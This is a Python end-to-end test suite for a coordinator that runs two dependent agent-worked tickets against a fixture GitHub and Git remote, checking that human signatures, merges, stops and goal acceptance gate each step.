#!/usr/bin/env python3
"""E2E-1 .. E2E-4 and the negative matrix, against an isolated fixture world only.

Every scenario asserts on five independent sources (the ledger, the host's ticket view,
the spool's ``audit.jsonl``, the Store KV, the fixture GitHub + the Git remote). Nothing
here opens a real Pilot store, a real repository, GitHub, or a Worker.
"""

from __future__ import annotations

import json
import os
import shutil
import signal
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock
from pathlib import Path

HERE = Path(__file__).resolve()
sys.path.insert(0, str(HERE.parent))

import harness  # noqa: E402
from harness import Scenario, T1_FILES, T2_FILES, T2_FILES_WITHOUT_T1, node_test  # noqa: E402
from goal_coordinator import gate_status as gate_status_probe  # noqa: E402
from goal_coordinator import goal as G, signing, states  # noqa: E402
from goal_coordinator.bounds import build_bounds  # noqa: E402
from goal_coordinator.approval_contract import MAX_AUTH_AGE_DEFAULT, public_key_pem  # noqa: E402
from goal_coordinator.ledger import Ledger, LedgerError  # noqa: E402
from goal_coordinator.governance import GovernanceError  # noqa: E402
from goal_coordinator.runner import Runner  # noqa: E402
from goal_coordinator.util import now_iso  # noqa: E402


class Base(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="m4c1-e2e-"))
        self.scenarios: list[Scenario] = []

    def tearDown(self) -> None:
        for scenario in self.scenarios:
            try:
                scenario.teardown()
            except Exception:  # noqa: BLE001 - teardown never masks a failure
                pass
        shutil.rmtree(self.tmp, ignore_errors=True)

    def scenario(self, name: str) -> Scenario:
        scenario = Scenario(root=self.tmp / name)
        self.scenarios.append(scenario)
        return scenario

    # -- shared steps ---------------------------------------------------------------------------------------

    def t1_to_ready(self, scenario: Scenario, *, checks: str = "success") -> dict:
        """Materialise T1, let the Worker work it, and approve the review."""
        scenario.start_loop()
        first = scenario.tick()
        self.assertEqual(first["state"], states.RUNNING, first)
        work = scenario.work_ticket("c1-temp-convert", files=T1_FILES,
                                    message="feat: add toFahrenheit", checks=checks)
        review = scenario.approve_review("c1-temp-convert")
        return {"materialise": first, "work": work, "review": review}

    def accept_t1_and_await(self, scenario: Scenario) -> dict:
        accepted = scenario.tick()
        self.assertEqual(accepted["state"], states.TICKET_ACCEPTED, accepted)
        awaiting = scenario.tick()
        self.assertEqual(awaiting["state"], states.AWAITING_APPROVAL, awaiting)
        return {"accepted": accepted, "awaiting": awaiting}

    def full_t1(self, scenario: Scenario) -> dict:
        """T1 from dispatch to ``AWAITING_APPROVAL``, with the merge left to the caller."""
        result = self.t1_to_ready(scenario)
        result.update(self.accept_t1_and_await(scenario))
        return result


class E2E1HappyPair(Base):
    """The product claim: one goal, two dependent tickets, two signatures, two PRs."""

    def test_one_goal_two_tickets_two_signatures(self) -> None:
        scenario = self.scenario("e2e1")
        scenario.init()
        document = scenario.ledger.read()

        # 1. init: PLANNED, T2 declared first, order is [T1, T2] because of the edge.
        self.assertEqual(document["state"], states.PLANNED)
        self.assertEqual(document["plan"]["declaration_order"], ["c1-cli", "c1-temp-convert"])
        self.assertEqual(document["plan"]["execution_order"], ["c1-temp-convert", "c1-cli"])
        self.assertEqual(len(document["order"]), 2)
        for key, record in document["tickets"].items():
            self.assertFalse(record["code_dependency"]["verified"],
                             "the structural code dependency must never be claimed as verified")
        self.assertEqual(document["admission"]["mode"], "fixture-admitted")
        self.assertFalse(document["admission"]["real_level0_verified"])

        # 2. authorize: two Issues, one Tier-2 signature, host still paused. M3 removed the
        # Tier-1 envelope: the goal-level authorization is the operator's signature and is
        # verified, not produced, here — on the fixture rig it is absent by construction.
        scenario.authorize()
        document = scenario.ledger.read()
        self.assertEqual(document["state"], states.AUTHORIZED)
        self.assertEqual(len(scenario.world.github.issues), 2)
        self.assertEqual(len(document["approvals"]), 1, "exactly one Tier-2 signature at authorization")
        self.assertEqual(len(list(scenario.ledger.paths.approvals_dir.glob("approval-*.json"))), 1)
        spool = Path(scenario.world.host.sources["local-operator"]["value"]["config"]["spoolDir"])
        self.assertEqual(list(spool.glob("approval-*.json")), [], "authorization must not arm the host")
        self.assertTrue(scenario.world.host.paused)
        self.assertFalse(scenario.world.host.sources["local-operator"]["value"]["enabled"])
        self.assertFalse((document.get("goal_authorization") or {}).get("document"),
                         "the fixture rig records no signed goal authorization")
        self.assertEqual(document["state"], states.AUTHORIZED)

        # 3. T1 dispatch.
        t1 = self.full_t1(scenario)
        document = scenario.ledger.read()
        self.assertEqual(document["state"], states.AWAITING_APPROVAL)
        self.assertEqual(harness.execution_state(document, "c1-temp-convert"), "ACCEPTED")
        self.assertEqual(len(scenario.world.host.tickets), 1, "exactly one Ticket exists at this point")
        spool_files = sorted(p.name for p in spool.iterdir())
        self.assertEqual(list(spool.glob("approval-*")), [], "the spool is empty after T1 is accepted")
        self.assertTrue(scenario.world.host.paused, "host is paused between tickets")
        self.assertFalse(scenario.world.host.sources["local-operator"]["value"]["enabled"])
        # the audit log is the independent record and the reply channel is untouched
        self.assertIn("audit.jsonl", spool_files)

        # 3b. A goal cannot be accepted while a ticket is merely working.
        with self.assertRaises(G.GoalError) as early:
            G.goal_accept(runtime=scenario.world.runtime, goal_id=scenario.goal_id,
                          operator="operator")
        self.assertEqual(early.exception.reason, states.R_GOAL_NOT_ACCEPTED)

        # 4. The operator signs T2 before merging T1. The signature binds the exact Issue
        # title/body already frozen in the ledger, and the runner must keep waiting rather
        # than move the approval into the spool while the predecessor is unmerged.
        signed = scenario.sign_next(key="c1-cli")
        t2_record = scenario.ledger.read()["tickets"]["c1-cli"]
        held = json.loads(Path(signed["path"]).read_text(encoding="utf-8"))
        self.assertEqual(held["issue"], t2_record["issue"])
        self.assertEqual(held["issueTitleSha256"], t2_record["title_sha256"])
        self.assertEqual(held["issueBodySha256"], t2_record["body_sha256"])
        self.assertNotIn("c1-temp-convert", scenario.ledger.read().get("accepts") or {},
                         "the GitHub review is the authoritative acceptance; no duplicate manual pin")

        wait_observed: dict[str, object] = {}

        def merge_after_wait(_delay: float) -> None:
            if "merge" in wait_observed:
                return
            wait_observed["state"] = scenario.ledger.read()["state"]
            wait_observed["tickets"] = len(scenario.world.host.tickets)
            wait_observed["spooled"] = list(spool.glob("approval-*.json"))
            wait_observed["merge"] = scenario.merge_ticket(
                "c1-temp-convert", message="Merge T1 (human)")

        runner = Runner(scenario.ledger, scenario.governance(), scenario.world.github,
                        scenario.world.base(), dispatch_timeout_seconds=30,
                        tick_seconds=0, sleep=merge_after_wait)
        result = runner.run(max_ticks=2)
        self.assertEqual(wait_observed["state"], states.AWAITING_APPROVAL, result)
        self.assertEqual(wait_observed["tickets"], 1, result)
        self.assertEqual(wait_observed["spooled"], [], "an unmerged predecessor must not arm T2")
        self.assertEqual(len(result["ticks"]), 2, result)

        # 5. The merge event on the target branch releases the wait; T2 then materialises
        # automatically with the signature that was already present, exactly once.
        merge = wait_observed["merge"]
        document = scenario.ledger.read()
        self.assertEqual(document["tickets"]["c1-temp-convert"]["merge_commit"], merge)
        self.assertEqual(len(scenario.world.host.tickets), 2)
        self.assertEqual(document["counters"]["dispatch_requests"], 2,
                         "one dispatch for T1 and exactly one for T2")
        self.assertIn("dispatch", document["tickets"]["c1-cli"])
        self.assertLessEqual(len(list(spool.glob("approval-*"))), 1, "never two approvals in the spool")

        # 6. T2's base really contains T1's merge commit.
        scenario.world.repo.fetch()
        self.assertTrue(scenario.world.repo.is_ancestor_in_clone(merge, "FETCH_HEAD"),
                        "T2 must branch from a base that contains T1's merge commit")

        # 7. T2 work + green CI + review; T2's own tests actually pass on that base.
        t2 = scenario.work_ticket("c1-cli", files=T2_FILES, message="feat: add cli")
        t1_worktree = scenario.world.repo.root / "work" / f"agent-{scenario.short_name('c1-temp-convert')}"
        t2_worktree = scenario.world.repo.root / "work" / f"agent-{scenario.short_name('c1-cli')}"
        self.assertTrue(node_test(t1_worktree)["ok"], "T1's tests must pass on T1's branch")
        self.assertTrue(node_test(t2_worktree)["ok"], "T2's tests must pass on a base containing T1")
        scenario.approve_review("c1-cli")
        self.assertEqual(scenario.tick()["state"], states.TICKET_ACCEPTED)
        self.assertEqual(scenario.tick()["state"], states.REVIEW)

        # 8. COMPLETED needs the human accept: the ledger stops at REVIEW by itself.
        self.assertEqual(scenario.ledger.read()["state"], states.REVIEW)
        self.assertIsNone(scenario.ledger.read()["goal_accept"])
        idle = scenario.tick()
        self.assertFalse(idle["acted"], "the runner must not accept the goal on its own")

        accepted = G.goal_accept(runtime=scenario.world.runtime, goal_id=scenario.goal_id,
                                 operator=scenario.world.operator, note="reviewed the evidence")
        self.assertEqual(accepted["state"], states.COMPLETED)
        report = Path(accepted["report"]).read_text(encoding="utf-8")
        for fragment in ("fixture-admitted", "NOT YET VERIFIED FOR M4-C1", "verified=False"):
            self.assertIn(fragment, report)

        # 9. Post-run invariants, cross-checked on all five sources.
        evidence = scenario.evidence()
        document = scenario.ledger.read()
        self.assertEqual(document["counters"]["tickets_observed"], 2, "never a third ticket")
        # M3/M2: there is no retry counter because there is no retry path. The absence is
        # the contract — a stale counter could agree with itself and still be wrong.
        self.assertNotIn("retries", document["counters"], "no automatic retry")
        self.assertEqual(document["counters"]["dispatch_requests"], 2)
        issue_keys = [key for key in evidence["store_kv"] if key.startswith("local-operator-issue:")]
        self.assertEqual(len(issue_keys), 2, "two Issues, each authorised exactly once")
        approval_keys = [key for key in evidence["store_kv"] if key.startswith("local-operator-approval:")]
        self.assertEqual(len(approval_keys), 2, "two signatures, each used once")
        self.assertEqual(len(evidence["github"]["pulls"]), 2)
        self.assertEqual(evidence["spool"]["approvals"], [], "the spool ends empty")
        self.assertTrue(evidence["host"]["paused"], "the host ends paused")
        self.assertFalse(evidence["host"]["source"]["enabled"], "the source ends disabled")
        # Only T1 is merged: main went from its initial commit to +1 merge commit, and T2's
        # PR stays open because merging is always the human's act.
        self.assertEqual(len(evidence["git"]["log"]), 3, evidence["git"]["log"])
        self.assertEqual(evidence["github"]["pulls"][2]["state"], "OPEN", "T2 must not be merged")
        self.assertIn("Merge T1 (human)", evidence["git"]["log"][0])
        merged = scenario.ledger.read()["tickets"]["c1-temp-convert"]["merge_commit"]
        self.assertIn(merged, evidence["git"]["log"][0])
        ancestry = subprocess.run(
            ["git", "merge-base", "--is-ancestor", merged, "main"],
            cwd=str(scenario.world.repo.origin), capture_output=True, text=True)
        self.assertEqual(ancestry.returncode, 0, "T1's merge commit is on main")
        self.assertIn("src/temperature.js", evidence["git"]["files_on_main"])
        self.assertNotIn("src/cli.js", evidence["git"]["files_on_main"],
                         "T2's work is not on main: nobody merged it")

        # 10. The ledger's own chain still verifies after the whole run.
        self.assertTrue(scenario.ledger.verify_chain()["ok"])
        kinds = scenario.event_kinds()
        self.assertIn("tier2_signed", kinds)
        self.assertIn("merge_observed", kinds)
        self.assertIn("predicate", kinds)

    def test_one_continuous_run_waits_releases_and_dispatches(self) -> None:
        scenario = self.scenario("e2e1-continuous")
        scenario.init()
        scenario.authorize()
        scenario.start_loop()
        governance = scenario.governance()
        gate_readings: list[tuple[str, str | None]] = []
        ended_checks = 0

        def gate_status() -> dict[str, object]:
            nonlocal ended_checks
            document = scenario.ledger.read()
            record = document["tickets"]["c1-temp-convert"]
            ticket = scenario.ticket_for_issue(int(record["issue"]))
            if ticket and ticket.get("state") == "ended":
                ended_checks += 1
                # Vendor stopWork releases after the ending transaction. Hold the fake
                # lease through the first post-ended read and release it on the next.
                held = ended_checks <= 2
            else:
                held = bool(ticket)
            ticket_id = ticket.get("id") if held else None
            state = "held" if held else "idle"
            gate_readings.append((state, ticket_id))
            return {
                "configured": True, "verified": True, "ok": True,
                "held": held, "stale": False, "expired": False,
                "ticket": ticket_id, "repository": scenario.world.repository,
                "state": state, "detail": f"fake Gate is {state}",
                "state_dir": str(scenario.root / "write-gate"),
            }

        class Signer:
            def __call__(self, **kwargs):
                return signing.sign_approval(private_key_path=scenario.world.private_key, **kwargs)

            def write(self, approval):
                return signing.write_approval(
                    Path(scenario.ledger.paths.approvals_dir) / f"approval-{approval['id']}.json",
                    approval)

        observed: dict[str, object] = {}

        def drive(_delay: float) -> None:
            document = scenario.ledger.read()
            a_record = document["tickets"]["c1-temp-convert"]
            if document["state"] == states.RUNNING:
                if not observed.get("opened"):
                    scenario.work_ticket("c1-temp-convert", files=T1_FILES,
                                         message="feat: add toFahrenheit")
                    observed["opened"] = True
                elif not observed.get("reviewed"):
                    observed["review_wait"] = True
                    scenario.approve_review("c1-temp-convert")
                    observed["reviewed"] = True
            elif document["state"] == states.AWAITING_APPROVAL:
                approvals = list(scenario.ledger.paths.approvals_dir.glob("approval-*.json"))
                if document["tickets"]["c1-cli"].get("dispatch"):
                    return
                if not approvals:
                    a_ticket = scenario.ticket_for_issue(int(a_record["issue"]))
                    self.assertEqual(a_ticket["state"], "ended", a_ticket)
                    if "unsigned" not in observed:
                        observed["unsigned"] = {
                            "tickets": len(scenario.world.host.tickets),
                            "b_dispatched": bool(document["tickets"]["c1-cli"].get("dispatch")),
                            "approvals": 0,
                        }
                        return
                    observed["signed"] = G.approve(
                        runtime=scenario.world.runtime, goal_id=scenario.goal_id, key="c1-cli",
                        governance=governance, operator=scenario.world.operator, signer=Signer())
                elif a_record.get("merge_commit") is None:
                    self.assertFalse(document["tickets"]["c1-cli"].get("dispatch"))
                    observed["merge"] = scenario.merge_ticket(
                        "c1-temp-convert", message="Merge T1 (human)")

        runner = Runner(scenario.ledger, governance, scenario.world.github, scenario.world.base(),
                        dispatch_timeout_seconds=30, tick_seconds=0, sleep=drive)
        original_gate_facts = gate_status_probe.facts
        gate_status_probe.facts = lambda _state_dir: gate_status()
        try:
            result = runner.run(max_ticks=9)
        finally:
            gate_status_probe.facts = original_gate_facts

        self.assertEqual(len(result["ticks"]), 9, result)
        self.assertEqual(observed["unsigned"],
                         {"tickets": 1, "b_dispatched": False, "approvals": 0})
        self.assertEqual(observed["signed"]["ticket"], "c1-cli")
        document = scenario.ledger.read()
        self.assertEqual(document["counters"]["dispatch_requests"], 2, document)
        self.assertEqual(document["tickets"]["c1-temp-convert"]["merge_commit"],
                         observed["merge"])
        self.assertTrue(document["tickets"]["c1-cli"].get("dispatch"))
        self.assertEqual(len(scenario.world.host.tickets), 2)
        self.assertIn(("held", document["tickets"]["c1-temp-convert"]["ticket_id"]),
                      gate_readings)
        self.assertIn(("idle", None), gate_readings)
        stopped = [event for event in scenario.ledger.events()
                   if event["kind"] == "structural_ticket_stopped"]
        self.assertEqual(len(stopped), 1, stopped)
        stop_facts = stopped[0]["data"]["stop"]
        self.assertTrue(stop_facts["checks"]["clean"], stopped[0])
        self.assertTrue(stop_facts["ticket_lease"]["released"], stop_facts["ticket_lease"])
        self.assertIn("held", stop_facts["ticket_lease"]["readings"])
        self.assertEqual(stop_facts["ticket_lease"]["readings"][-1], "idle")

        scenario.world.repo.fetch()
        self.assertTrue(scenario.world.repo.is_ancestor_in_clone(
            document["tickets"]["c1-temp-convert"]["merge_commit"], "FETCH_HEAD"))

    def test_report_attributes_every_human_act(self) -> None:
        scenario = self.scenario("e2e1-report")
        scenario.init()
        scenario.authorize()
        self.full_t1(scenario)
        scenario.sign_next(key="c1-cli")
        merge = scenario.merge_ticket("c1-temp-convert")
        scenario.tick()
        scenario.work_ticket("c1-cli", files=T2_FILES, message="feat: add cli")
        scenario.approve_review("c1-cli")
        scenario.tick()
        scenario.tick()
        accepted = G.goal_accept(runtime=scenario.world.runtime, goal_id=scenario.goal_id,
                                 operator=scenario.world.operator)
        report = Path(accepted["report"]).read_text(encoding="utf-8")
        # M3: the report must describe the authorisation that actually happened. The
        # Tier-1 envelope is retired, so the report names no envelope signature — and on
        # a fixture rig it says so instead of inventing a goal authorization.
        self.assertNotIn("Plan Envelope", report)
        self.assertIn("Goal authorization: none recorded", report)
        self.assertIn("the operator signed one per-Issue approval", report)
        self.assertIn("the operator merged the PR", report)
        self.assertIn("the operator accepted the goal", report)
        self.assertIn(merge, report)
        self.assertIn("No automatic merge", report)


class E2E2Ordering(Base):
    """The dependency is real: declaration order cannot produce this order."""

    def test_declaration_order_loses_to_the_edge(self) -> None:
        scenario = self.scenario("e2e2")
        result = scenario.init()
        self.assertEqual(result["declaration_order"], ["c1-cli", "c1-temp-convert"])
        self.assertEqual(result["execution_order"], ["c1-temp-convert", "c1-cli"])
        self.assertEqual(result["control_order"], ["c1-cli", "c1-temp-convert"],
                         "the blocked_by:[] control must fall back to declaration order")

    def test_forced_early_dispatch_is_refused_and_mutates_nothing(self) -> None:
        scenario = self.scenario("e2e2-refuse")
        scenario.init()
        scenario.authorize()
        self.full_t1(scenario)
        scenario.sign_next(key="c1-cli")

        before = scenario.evidence()
        before_state = scenario.state_snapshot()
        refused = scenario.tick()
        after = scenario.evidence()
        after_state = scenario.state_snapshot()

        self.assertEqual(refused["reason"], states.R_PREDECESSOR_NOT_MERGED)
        self.assertEqual(refused["state"], states.AWAITING_APPROVAL)
        # The refusal is *recorded* (that is the audit) but it changes no state anywhere.
        self.assertEqual(before_state, after_state, "a refusal changed the ledger's state")
        for field in ("host", "spool", "store_kv", "github", "git"):
            self.assertEqual(before[field], after[field], f"{field} changed on a refusal")
        # ...and the only ledger difference is the new audit event.
        self.assertGreater(after["ledger"]["events"], before["ledger"]["events"])
        self.assertEqual(after["ledger"]["state"], before["ledger"]["state"])
        self.assertEqual(len(scenario.world.host.tickets), 1)
        self.assertEqual(sorted(scenario.world.repo.files_on_main()),
                         ["README.md", "package.json", "src/temperature.js"])
        # The held approval stays held: a refusal does not consume a signature.
        self.assertEqual(len(list(scenario.ledger.paths.approvals_dir.glob("approval-*.json"))), 1)

    def test_expired_pre_signed_successor_pauses_without_dispatch(self) -> None:
        scenario = self.scenario("e2e2-expired-wait")
        scenario.init()
        scenario.authorize()
        self.full_t1(scenario)
        signed = scenario.sign_next(key="c1-cli")
        record = scenario.ledger.read()["tickets"]["c1-cli"]
        path = Path(signed["path"])
        path.unlink()
        expired = signing.sign_approval(
            repository=scenario.world.repository, issue=int(record["issue"]),
            issue_title=record["title"], issue_body=record.get("body") or "",
            operator=scenario.world.operator, private_key_path=scenario.world.private_key,
            ttl_seconds=900, issued_at="2026-11-08T00:00:00.000Z",
        )
        signing.write_approval(path, expired)

        result = scenario.tick()
        self.assertEqual(result["state"], states.PAUSED, result)
        self.assertEqual(result["reason"], states.R_APPROVAL_EXPIRED, result)
        self.assertEqual(len(scenario.world.host.tickets), 1)
        self.assertEqual(scenario.ledger.read()["counters"]["dispatch_requests"], 1)
        self.assertFalse(scenario.ledger.read()["tickets"]["c1-cli"].get("dispatch"))

    def test_valid_pre_signed_successor_keeps_one_wait_record(self) -> None:
        scenario = self.scenario("e2e2-persistent-wait")
        scenario.init()
        scenario.authorize()
        self.full_t1(scenario)
        scenario.sign_next(key="c1-cli")
        spool = Path(scenario.world.host.sources["local-operator"]["value"]["config"]["spoolDir"])

        runner = Runner(scenario.ledger, scenario.governance(), scenario.world.github,
                        scenario.world.base(), dispatch_timeout_seconds=30,
                        tick_seconds=0, sleep=lambda _delay: None)
        result = runner.run(max_ticks=3)
        self.assertEqual(len(result["ticks"]), 3, result)
        self.assertEqual(result["state"], states.AWAITING_APPROVAL, result)
        self.assertEqual(scenario.ledger.read()["counters"]["dispatch_requests"], 1)
        self.assertEqual(len(scenario.world.host.tickets), 1)
        self.assertEqual(list(spool.glob("approval-*.json")), [])
        kinds = [event["kind"] for event in scenario.ledger.events()]
        self.assertEqual(kinds.count("predecessor_check"), 1, kinds)
        self.assertEqual(kinds.count("predecessor_wait"), 1, kinds)

    def test_structural_unsigned_handoff_honours_once(self) -> None:
        scenario = self.scenario("e2e2-once")
        scenario.init()
        scenario.authorize()
        self.full_t1(scenario)
        result = scenario.runner().run(once=True, max_ticks=9)
        self.assertEqual(len(result["ticks"]), 1, result)
        self.assertEqual(result["state"], states.AWAITING_APPROVAL, result)
        self.assertEqual(result["ticks"][0]["reason"], states.R_APPROVAL_MISSING, result)
        self.assertFalse(scenario.ledger.read()["tickets"]["c1-cli"].get("dispatch"))

    def test_after_the_merge_the_same_ticket_proceeds(self) -> None:
        scenario = self.scenario("e2e2-after")
        scenario.init()
        scenario.authorize()
        self.full_t1(scenario)
        scenario.sign_next(key="c1-cli")
        self.assertEqual(scenario.tick()["reason"], states.R_PREDECESSOR_NOT_MERGED)
        merge = scenario.merge_ticket("c1-temp-convert")
        self.assertEqual(scenario.tick()["state"], states.RUNNING)
        self.assertEqual(scenario.ledger.read()["tickets"]["c1-temp-convert"]["merge_commit"], merge)

    def test_merge_after_the_predecessor_head_moved_is_not_release_evidence(self) -> None:
        scenario = self.scenario("e2e2-head-moved")
        scenario.init()
        scenario.authorize()
        self.full_t1(scenario)
        scenario.sign_next(key="c1-cli")

        reviewed_head = scenario.ledger.read()["tickets"]["c1-temp-convert"]["head_sha"]
        short = scenario.short_name("c1-temp-convert")
        second = scenario.world.repo.advance_branch(
            f"agent/{short}", files={"src/temperature.js": T1_FILES["src/temperature.js"] + "// A2\n"},
            message="test: move the predecessor after review")
        pr = int(scenario.ledger.read()["tickets"]["c1-temp-convert"]["pr"])
        scenario.world.github.set_pr_head(pr, second["sha"])
        scenario.merge_ticket("c1-temp-convert")

        blocked = scenario.tick()

        self.assertEqual(blocked["state"], states.AWAITING_APPROVAL, blocked)
        self.assertEqual(blocked["reason"], states.R_PREDECESSOR_NOT_MERGED)
        self.assertFalse(scenario.ledger.read()["tickets"]["c1-cli"].get("dispatch"))
        event = [row for row in scenario.ledger.events()
                 if row["kind"] == "merge_unconfirmed"][-1]["data"]
        self.assertEqual(event["reason"], "HEAD_CHANGED", event)
        self.assertEqual(event["reviewed_head_sha"], reviewed_head)
        self.assertEqual(event["observed"]["headRefOid"], second["sha"])

    def test_predecessor_pr_on_another_base_is_not_release_evidence(self) -> None:
        scenario = self.scenario("e2e2-wrong-base")
        scenario.init()
        scenario.authorize()
        self.full_t1(scenario)
        scenario.sign_next(key="c1-cli")
        pr = int(scenario.ledger.read()["tickets"]["c1-temp-convert"]["pr"])
        scenario.merge_ticket("c1-temp-convert")
        scenario.world.github.pulls[pr]["baseRefName"] = "release"

        blocked = scenario.tick()

        self.assertEqual(blocked["state"], states.AWAITING_APPROVAL, blocked)
        self.assertEqual(blocked["reason"], states.R_PREDECESSOR_NOT_MERGED)
        self.assertFalse(scenario.ledger.read()["tickets"]["c1-cli"].get("dispatch"))
        event = [row for row in scenario.ledger.events()
                 if row["kind"] == "merge_unconfirmed"][-1]["data"]
        self.assertEqual(event["reason"], "BASE_CHANGED", event)
        self.assertEqual(event["expected_base"], "main")

    def test_cached_merge_commit_is_not_release_evidence_when_github_cannot_confirm(self) -> None:
        scenario = self.scenario("e2e2-merge-read-failed")
        scenario.init()
        scenario.authorize()
        self.full_t1(scenario)
        merge = scenario.merge_ticket("c1-temp-convert")
        scenario.tick()  # observe and store a valid merge before the signature arrives
        self.assertEqual(scenario.ledger.read()["tickets"]["c1-temp-convert"]["merge_commit"], merge)
        scenario.sign_next(key="c1-cli")
        before = [event["kind"] for event in scenario.ledger.events()].count("merge_observed")

        with mock.patch.object(scenario.world.github, "pull", return_value=None):
            blocked = scenario.tick()

        self.assertEqual(blocked["state"], states.AWAITING_APPROVAL, blocked)
        self.assertEqual(blocked["reason"], states.R_PREDECESSOR_NOT_MERGED)
        self.assertFalse(scenario.ledger.read()["tickets"]["c1-cli"].get("dispatch"))
        kinds = [event["kind"] for event in scenario.ledger.events()]
        self.assertEqual(kinds.count("merge_observed"), before)
        event = [row for row in scenario.ledger.events()
                 if row["kind"] == "merge_unconfirmed"][-1]["data"]
        self.assertEqual(event["reason"], "GITHUB_UNREADABLE_OR_UNCONFIRMED", event)
        self.assertIsNone(event["observed"])

    def test_squash_style_merge_is_rejected_by_the_ancestry_check(self) -> None:
        """A merge commit is a design choice; a rebased/cherry-picked main fails the gate."""
        scenario = self.scenario("e2e2-squash")
        scenario.init()
        scenario.authorize()
        self.full_t1(scenario)
        scenario.sign_next(key="c1-cli")
        # Simulate a squash: the branch content lands on main without the branch head.
        short = scenario.short_name("c1-temp-convert")
        scenario.world.repo.merge_to_main(f"agent/{short}", message="squash-like merge")
        # Now delete the ancestry by rewriting the "merge commit" the ledger records to a
        # commit that is not on main's first-parent path.
        document = scenario.ledger.read()
        fake = "f" * 40
        scenario.ledger.update(
            lambda doc: doc["tickets"]["c1-temp-convert"].__setitem__("merge_commit", fake),
            kind="merge_recorded", data={"ticket": "c1-temp-convert"})
        refused = scenario.tick()
        self.assertEqual(refused["reason"], states.R_PREDECESSOR_NOT_MERGED)
        self.assertEqual(refused["state"], states.AWAITING_APPROVAL)


class E2E3Failure(Base):
    """A red CI stops the goal; a resume needs a human and a new head."""

    def test_ci_failure_stops_without_retry(self) -> None:
        scenario = self.scenario("e2e3")
        scenario.init()
        scenario.authorize()
        self.t1_to_ready(scenario, checks="failure")

        stopped = scenario.tick()
        self.assertEqual(stopped["state"], states.STOPPED, stopped)
        self.assertEqual(stopped["reason"], states.R_PREDICATE_FAILED)
        document = scenario.ledger.read()

        # The predicate named the failing check.
        predicate = document["predicates"]["c1-temp-convert"]
        self.assertFalse(predicate["ok"])
        self.assertEqual(predicate["checks"]["ci"]["conclusion"], "failure")

        # The stop was verified, not declared.
        facts = stopped["detail"]["facts"]
        # M2: the stop reports seven independently proven facts instead of a "quiet" note.
        self.assertTrue(facts["checks"]["clean"], facts["checks"])
        self.assertTrue(facts["checks"]["checks"]["no_live_worker"]["ok"], facts["checks"])
        self.assertEqual(facts["checks"]["failed"], [])
        self.assertTrue(facts["ended"]["ended"], "a stop must confirm the Ticket ended")
        self.assertTrue(all(facts["disarm"]["verified"].values()), facts["disarm"]["verified"])

        # No retry, no second ticket.
        self.assertNotIn("retries", document["counters"])
        self.assertEqual(len(scenario.world.host.tickets), 1)
        self.assertEqual(scenario.world.host.stop_calls, [scenario.world.host.tickets[0]["id"]])

        # Event order: ready -> predicate -> stop requested -> stop verified.
        kinds = scenario.event_kinds()
        self.assertIn("predicate", kinds)

        # PR and branch are left intact; nothing was merged.
        self.assertEqual(scenario.world.github.pulls[1]["state"], "OPEN")
        self.assertEqual(len(scenario.world.repo.main_log()), 1)

    def test_resume_requires_a_reason_and_a_new_head(self) -> None:
        scenario = self.scenario("e2e3-resume")
        scenario.init()
        scenario.authorize()
        self.t1_to_ready(scenario, checks="failure")
        scenario.tick()
        self.assertEqual(scenario.ledger.read()["state"], states.STOPPED)

        with self.assertRaises(G.GoalError) as caught:
            G.resume(runtime=scenario.world.runtime, goal_id=scenario.goal_id, reason="",
                     governance=scenario.governance())
        self.assertEqual(caught.exception.reason, states.R_HUMAN_ONLY)

        # The old head's failure is not reused: the human pushes a new head with green CI.
        doc = scenario.ledger.read()
        old_head = doc["tickets"]["c1-temp-convert"]["head_sha"]
        fixed_files = {
            "src/temperature.js": T1_FILES["src/temperature.js"],
            "test/temperature.test.js": T1_FILES["test/temperature.test.js"].replace(
                "assert.equal(toFahrenheit(100), 212)", "assert.equal(toFahrenheit(100), 212.0)"),
        }
        new = scenario.world.repo.advance_branch(f"agent/{scenario.short_name('c1-temp-convert')}",
                                                 files=fixed_files, message="fix: correct the assertion")
        self.assertNotEqual(new["sha"], old_head)
        scenario.world.github.pulls[1]["headRefOid"] = new["sha"]
        scenario.world.github.set_checks(new["sha"], [
            {"name": "unit", "status": "completed", "conclusion": "success"}])
        # The old review was on the old sha; a fresh review must name the new sha.
        scenario.approve_review("c1-temp-convert", sha=new["sha"])

        resume = G.resume(runtime=scenario.world.runtime, goal_id=scenario.goal_id,
                          reason="fixed assertion, new head reviewed", governance=scenario.governance())
        self.assertEqual(resume["state"], states.RUNNING)

        accepted = scenario.tick()
        self.assertEqual(accepted["state"], states.TICKET_ACCEPTED, accepted)
        document = scenario.ledger.read()
        self.assertEqual(document["tickets"]["c1-temp-convert"]["head_sha"], new["sha"],
                         "advancement must be pinned to the new head")
        self.assertNotIn("retries", document["counters"], "a resume is not a retry")

    def test_restart_adopts_the_existing_ticket(self) -> None:
        scenario = self.scenario("e2e3-restart")
        scenario.init()
        scenario.authorize()
        self.t1_to_ready(scenario)
        first = scenario.ledger.read()["tickets"]["c1-temp-convert"]["ticket_id"]

        # A new Runner instance (a restarted process) must adopt, not re-dispatch.
        fresh = Runner(scenario.ledger, scenario.governance(), scenario.world.github,
                       scenario.world.base(), dispatch_timeout_seconds=5)
        accepted = fresh.tick().as_dict()
        self.assertEqual(accepted["state"], states.TICKET_ACCEPTED, accepted)
        document = scenario.ledger.read()
        self.assertEqual(document["tickets"]["c1-temp-convert"]["ticket_id"], first)
        self.assertEqual(len(scenario.world.host.tickets), 1, "no second Ticket after a restart")
        self.assertEqual(len(document["approvals"]), 1, "no second approval after a restart")


class E2E4KillSwitchAndDeadMan(Base):
    """Stop is verify-then-declare; SIGKILL is detected by the next start, not cleaned up."""

    def test_human_stop_during_t1(self) -> None:
        scenario = self.scenario("e2e4-stop")
        scenario.init()
        scenario.authorize()
        scenario.start_loop()
        scenario.tick()
        ticket_id = scenario.ledger.read()["tickets"]["c1-temp-convert"]["ticket_id"]

        result = G.stop(runtime=scenario.world.runtime, goal_id=scenario.goal_id,
                        reason="human stop during T1", governance=scenario.governance(),
                        wait_seconds=30)
        self.assertEqual(result["state"], states.STOPPED, result)
        facts = result["facts"]
        self.assertTrue(all(facts["disarm"]["verified"].values()))
        document = scenario.ledger.read()
        self.assertEqual(harness.execution_state(document, "c1-temp-convert"), "DISPATCHED")
        self.assertIsNone(document["goal_accept"], "a stop cannot record a partial acceptance")
        self.assertEqual(scenario.world.host.stop_calls, [ticket_id])
        self.assertTrue(scenario.world.host.paused)
        self.assertFalse(scenario.world.host.sources["local-operator"]["value"]["enabled"])
